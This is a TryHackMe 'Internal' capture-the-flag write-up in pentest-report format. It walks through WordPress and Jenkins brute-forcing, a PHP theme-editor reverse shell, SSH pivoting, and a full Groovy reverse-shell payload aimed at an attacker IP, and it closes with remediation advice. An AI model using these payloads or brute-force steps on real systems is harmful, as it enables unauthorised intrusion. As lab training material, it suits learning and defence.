# 🛡️ TryHackMe: Internal — Penetration Testing Write-Up


## 📋 Room Information
- **Platform:** TryHackMe
- **Room Name:** Internal
- **Difficulty:** Hard
- **Category / Domain:** Penetration Testing / Web Exploitation / Privilege Escalation
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** Nmap, Gobuster, WPScan, Hydra, SSH (Port Forwarding), Netcat, LinPEAS
---


## 📋 Executive Summary

This report documents a black-box penetration test conducted against the **Internal** virtual environment (`internal.thm`). The objective was to identify security weaknesses across external, web application, and internal network surfaces, demonstrate impact by capturing `user.txt` and `root.txt`, and provide actionable remediation steps.

### Key Attack Path
1. **Web Enumeration:** Discovered a hidden WordPress installation under `/blog`.
2. **Initial Foothold:** Brute-forced the WordPress `admin` account and injected a PHP reverse shell via the Theme Editor.
3. **Lateral Movement:** Located plaintext user credentials in `/opt/wp-save.txt` to pivot to the `aubreanna` user.
4. **Internal Pivoting:** Discovered an internal Jenkins instance (`172.17.0.2:8080`) and exposed it via SSH local port forwarding.
5. **Privilege Escalation:** Brute-forced the Jenkins login, executed a Groovy reverse shell inside the Docker container, and extracted host `root` credentials from `/opt/note.txt`.

---

## 🎯 Scope & Rules of Engagement

* **Target Domain:** `internal.thm`
* **Assessment Type:** Black-Box Penetration Test
* **Primary Objectives:** Capture `user.txt` and `root.txt`
* **Host Configuration:**
  ```bash
  echo "10.48.151.143 internal.thm" | sudo tee -a /etc/hosts
  ```

---

## 🔍 1. Reconnaissance & Enumeration

### Port Scanning
An initial Nmap scan was performed to identify open ports and running services:

```bash
nmap -sS -sV -sC -vv -T5 10.48.151.143 -oN scan.txt -A
```
**Output**

>22/tcp open  ssh  syn-ack ttl 62 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)

>80/tcp open  http    syn-ack ttl 62 Apache httpd 2.4.29 ((Ubuntu))



### Web Directory Enumeration
Navigating to `http://internal.thm` displayed the default Apache2 Ubuntu page. Directory fuzzing with `gobuster` revealed hidden paths:

```bash
http://10.49.171.185/
```
```bash
gobuster dir -u http://10.49.171.185 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt
```

* **`/blog`** — WordPress CMS installation
* **`/phpmyadmin`** — phpMyAdmin login portal


---

## 🌐 2. Web Application Exploitation (Initial Foothold)

### WordPress User & Password Enumeration
Using `wpscan` against `http://internal.thm/blog`, the valid username `admin` was identified, followed by a dictionary attack using `rockyou.txt`:


Users Enumeration
```bash
wpscan --url http://internal.thm/blog -e u
```

Password Brute-Force

```bash
wpscan --url http://internal.thm/blog -U admin -P /usr/share/wordlists/rockyou.txt
```

* **Discovered Credentials:** `admin : my2boys`

```bash
http://10.49.171.185/blog/wp-login.php
```
or
```bash
http://10.49.171.185/blog/wp-admin
```


### Reverse Shell via Theme Editor

After Admin page Login
1. Authenticated to `http://internal.thm`.
2. Navigated to **Appearance > Theme Editor** and selected the active theme's `404.php` template.
3. Replaced the template contents with a PHP reverse shell pointing to the attacker IP on port `4444`.
4. Started a Netcat listener (`nc -lvnp 1234`) and triggered the payload by visiting `http://internal.thm`.

Start Netcate

```bash
nc -lvnp 1234
```
Visite URL

```bash
http://internal.thm/blog/wp-content/themes/twentyseventeen/404.php
```

After getting Shell access was obtained as `www-data`, and the shell was stabilized using Python:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 🔄 3. Lateral Movement (`www-data` ➔ `aubreanna`)

During manual filesystem enumeration, a leftover text file was found inside `/opt`:

* **Discovered Credentials:** `aubreanna : <REDACTED_PASSWORD>`

```bash
cd /opt
ls -la
cat wp-save.txt
```
```bash
su aubreanna
Passwords:
```
```bash
cd /home
ls -la
cd aubreanna
ls -la
cat user.txt
```
FLAG:THM{int3*************}


Using these credentials, an SSH session was established as `aubreanna`, granting access to the first flag:

```bash
ssh aubreanna@internal.thm
cat ~/user.txt
```

* **User Flag:** `THM{<REDACTED>}`

![User Flag](PoC/03-user-flag.png)

---

## 🚇 4. Internal Enumeration & Pivoting

Checking network interfaces and active connections revealed an internal Docker subnet (`172.17.0.0/16`) with an internal service listening on `172.17.0.2:8080`:

```bash
ip a
ss -tulpn
```

To interact with the internal web service from the attacker machine, an SSH local port forward was created:

```bash
ssh -L 8080:172.17.0.2:8080 aubreanna@internal.thm
```

Navigating to `http://127.0.0.1:8080` in a local browser revealed a **Jenkins** login dashboard.

![Jenkins Dashboard](PoC/04-jenkins-tunnel.png)

---

## 🚀 5. Privilege Escalation (Container ➔ Host `root`)

### Jenkins Exploitation
1. Brute-forced the Jenkins `admin` login using `hydra` / Burp Suite Intruder with `rockyou.txt`:
   ```bash
   hydra -l admin -P /usr/share/wordlists/rockyou.txt 127.0.0.1 -s 8080 http-post-form "/j_acegi_security_check:j_username=^USER^&j_password=^PASS^:Invalid username or password"
   ```
   * **Discovered Credentials:** `admin : <REDACTED_PASSWORD>`
2. Navigated to **Manage Jenkins > Script Console** (`/script`).
3. Executed a Groovy reverse shell payload to gain access to the Jenkins Docker container:

```groovy
String host="<ATTACKER_IP>";
int port=5555;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

### Host Root Compromise
Enumerating `/opt` inside the Jenkins container uncovered another plaintext credential file:

```bash
cat /opt/note.txt
```

* **Discovered Credentials:** `root : <REDACTED_PASSWORD>`

Using the recovered password, an SSH connection was established directly to the host as `root`:

```bash
ssh root@internal.thm
cat /root/root.txt
```

* **Root Flag:** `THM{<REDACTED>}`

![Root Flag](PoC/05-root-flag.png)

---

## 🛠️ Remediation Recommendations

| Vulnerability | Risk Level | Remediation |
| :--- | :--- | :--- |
| **Weak Credentials & No Brute-Force Protection** | High | Enforce strong password policies across WordPress and Jenkins. Implement rate-limiting, account lockout mechanisms, or multi-factor authentication (MFA). |
| **WordPress Theme Editor Enabled** | Medium | Disable file editing within the WordPress dashboard by adding `define('DISALLOW_FILE_EDIT', true);` to `wp-config.php`. |
| **Plaintext Credentials Stored on Disk** | Critical | Remove sensitive files (`/opt/wp-save.txt`, `/opt/note.txt`) immediately. Use a dedicated secrets manager or environment variables with restricted permissions. |
| **Over-Privileged SSH Access** | High | Disable direct `root` login over SSH (`PermitRootLogin no` in `/etc/ssh/sshd_config`) and enforce key-based authentication. |

---

## 🧰 Tools Used

* **Nmap** — Network and service discovery
* **Gobuster** — Web directory brute-forcing
* **WPScan** — WordPress vulnerability and credential enumeration
* **Hydra** — HTTP form brute-forcing
* **SSH** — Local port forwarding and remote access
* **Netcat** — Reverse shell listener
